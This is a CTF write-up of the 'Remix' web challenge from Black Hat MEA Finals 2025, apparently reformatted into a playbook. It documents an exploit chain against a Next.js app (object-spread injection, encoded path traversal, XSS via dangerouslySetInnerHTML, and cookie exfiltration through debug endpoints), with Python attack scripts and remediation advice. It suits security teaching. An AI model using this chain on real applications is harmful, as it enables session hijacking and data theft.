# Remix - Black Hat MEA Finals CTF 2025 Web Challenge Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-805864FFB08ECB74`
> Repository: Hope0351/CTF-collection
> Original path: 02-web/writeups/medium/remix-black-hat-mea-finals-ctf-2025-web-challenge-writeup-b3aaeb35ae5f.md
> Source: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/02-web/writeups/medium/remix-black-hat-mea-finals-ctf-2025-web-challenge-writeup-b3aaeb35ae5f.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

During the Black Hat MEA Finals CTF 2025 held in Riyadh (December 2, 2025), I tackled “Remix,” a challenging web security problem that required chaining multiple vulnerabilities in a Next.js application. This writeup documents my exploitation approach and the technical insights I gained.

## Concept

Reproduce the documented solution for Remix - Black Hat MEA Finals CTF 2025 Web Challenge Writeup and recover the flag.

## Objective

Reproduce the documented solution for Remix - Black Hat MEA Finals CTF 2025 Web Challenge Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed.

## Indicators

- 1. Object Spread Injection in API Endpoint
- 2. Path Traversal via URL Encoding
- 3. Dangerous Object Spread to DOM
- 4. Internal Exfiltration via Debug API

## Phases

### exploitation: 1. Object Spread Injection in API Endpoint

While analyzing /api/interactions.ts, I found dangerous user input handling: This pattern allows attackers to inject arbitrary properties beyond the intended remixId and content fields. I could inject properties like isDraft and draft that would be stored with the interaction object.

Documented artifact:
const interaction: Interaction = {
id: getNextInteractionId(),
username,
date: new Date().toISOString(),
...req.body // ← Spreads ALL properties from request body
};

### analysis: 2. Path Traversal via URL Encoding

The remix viewing page had an interesting URL handling pattern in /pages/remix/[id].tsx: The vulnerability chain works as follows: Visiting /remix/..%2Finteractions%2F123 React Router passes the encoded string to the component decodeURIComponent converts ..%2Finteractions%2F123 → ../interactions/123 The fetch call becomes /api/remixes/../interactions/123 Browser path normalization resolves this to /api/interactions/123 This allowed me to force the page to load interaction data as if it were remi

Documented artifact:
useEffect(() => {
if (id) {
fetchRemix(decodeURIComponent(id as string));
}
}, [id]);

const fetchRemix = async (slug: string) => {
const response = await fetch(`/api/remixes/${slug}`);
};

### analysis: 3. Dangerous Object Spread to DOM

The remix display component had a seemingly innocent draft preview feature: When isDraft is true, the entire draft object gets spread as props onto the button element. React's dangerouslySetInnerHTML is just another prop if I could inject it via the draft object, I would achieve XSS despite React's built-in protections.​

Documented artifact:
{remix.isDraft && (

 This remix is currently unreleased...

)}

### exfiltration: 4. Internal Exfiltration via Debug API

With outbound connections blocked, I needed a creative exfiltration method. The debug endpoint at /api/debug/mkdir.ts provided the solution: This endpoint creates directories in /tmp with user-controlled names. By encoding the cookie value into the directory name, I could store the flag in the filesystem, then retrieve it using the companion /api/debug/ls endpoint.

Documented artifact:
const targetPath = path.join('/tmp', folderPath);
fs.mkdirSync(targetPath, { recursive: true });

### exploitation: Step 1: Setting Up the Attack Environment

First, I registered an attacker account to interact with the API:

```text
import requests
import urllib.parse

BASE_URL = "http://challenge-url"
session = requests.Session()

# Register attacker account
session.post(f"{BASE_URL}/api/auth/register", json={
"username": "Professor",
"password": "password123"
})
```

### analysis: Step 2: Crafting the Malicious Payload

I constructed an XSS payload that would exfiltrate cookies via the internal debug API:

Documented artifact:
# XSS payload that exfiltrates cookies using internal API
xss_payload = """"""

# Create malicious interaction with injected properties
response = session.post(f"{BASE_URL}/api/interactions", json={
# Normal interaction fields
"remixId": "exploit",
"content": "Exploit content",

# Injected Remix-specific properties (vulnerability #1)
"title": "Exploit Remix",
"artist": "Professor",
"genre": "Synthwave",
"duration": "1:00",

# XSS trigger properties (vulnerability #3)
"isDraft": True,
"draft": {
"dangerouslySetInnerHTML": {
"__html": xss_payload
}
}
})

interaction_id = response.json()['id']
print(f"Created malicious interaction: {interaction_id}")

### exploitation: Step 3: Triggering the Exploit Chain

With the malicious interaction created, I used the path traversal vulnerability to trick the bot:

Documented artifact:
# Construct path traversal URL (vulnerability #2)
encoded_path = urllib.parse.quote(f"../interactions/{interaction_id}", safe='')
bot_path = f"remix/{encoded_path}"

print(f"Triggering bot with path: {bot_path}")

# Submit to bot endpoint
session.post(f"{BASE_URL}/api/bot", json={
"path": bot_path
})

### flag_recovery: Step 4: Retrieving the Exfiltrated Flag

After waiting a few seconds for the bot to execute, I queried the debug endpoint:

```text
import time

time.sleep(5) # Wait for bot execution

# List directories in /tmp
response = requests.get(f"{BASE_URL}/api/debug/ls", params={"path": "/"})
directories = response.json()

# Find the exfiltrated flag directory
for dir_name in directories:
if dir_name.startswith("EXFIL_"):
flag = dir_name.replace("EXFIL_FLAG_", "<REDACTED_FLAG>").replace("_", "")
print(f"Flag found: {flag}")
```

### exploitation: Attack Flow Visualization

The complete attack chain flows through these stages:

Documented artifact:
┌─────────────────────────────────────────────────────────────────────┐
│ 1. INJECTION PHASE │
│ Create malicious interaction with: │
│ • isDraft: true (enables draft rendering) │
│ • draft: { dangerouslySetInnerHTML: { __html: XSS } } │
└─────────────────────────────────────────────────────────────────────┘
↓
┌─────────────────────────────────────────────────────────────────────┐
│ 2. DELIVERY PHASE │
│ Trigger bot to visit: /remix/..%2Finteractions%2F{id} │
└─────────────────────────────────────────────────────────────────────┘
↓
┌─────────────────────────────────────────────────────────────────────┐
│ 3. TYPE CONFUSION PHASE │
│ • URL decoding: ..%2Finteractions%2F{id} → ../interactions/{id} │
│ • API fetch: /api/remixes/../interactions/{id} │
│ • Browser normalization: /api/interactions/{id} │
│ • Interaction loaded as "remix" data │
└─────────────────────────────────────────────────────────────────────┘
↓
┌─────────────────────────────────────────────────────────────────────┐
│ 4. XSS EXECUTION PHASE │
│ • React checks isDraft = true → renders draft section │
│ •  spreads props │
│ • dangerouslySetInnerHTML bypasses XSS protection │
│ • Payload execu

### analysis: Remediation Recommendations

Based on this exploit, I recommend the following security improvements: Input Validation: Implement strict allowlisting for API inputs Remove Debug Endpoints: Disable or remove debug/administrative endpoints in production environments Secure Cookie Configuration: Set httpOnly: true and sameSite: 'strict' on sensitive cookies Path Sanitization: Validate and sanitize all path parameters before using in fetch operations Prop Spreading Controls: Never spread untrusted objects directly onto React com

Documented artifact:
const allowedFields = ['remixId', 'content'];
const sanitized = Object.keys(req.body)
.filter(key => allowedFields.includes(key))
.reduce((obj, key) => ({ ...obj, [key]: req.body[key] }), {});

## Source

- Repository: `Hope0351/CTF-collection`
- Path: `02-web/writeups/medium/remix-black-hat-mea-finals-ctf-2025-web-challenge-writeup-b3aaeb35ae5f.md`
- Commit: `e11efb67c3cc20678541ccef948f8fdc52ea764d`
- URL: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/02-web/writeups/medium/remix-black-hat-mea-finals-ctf-2025-web-challenge-writeup-b3aaeb35ae5f.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
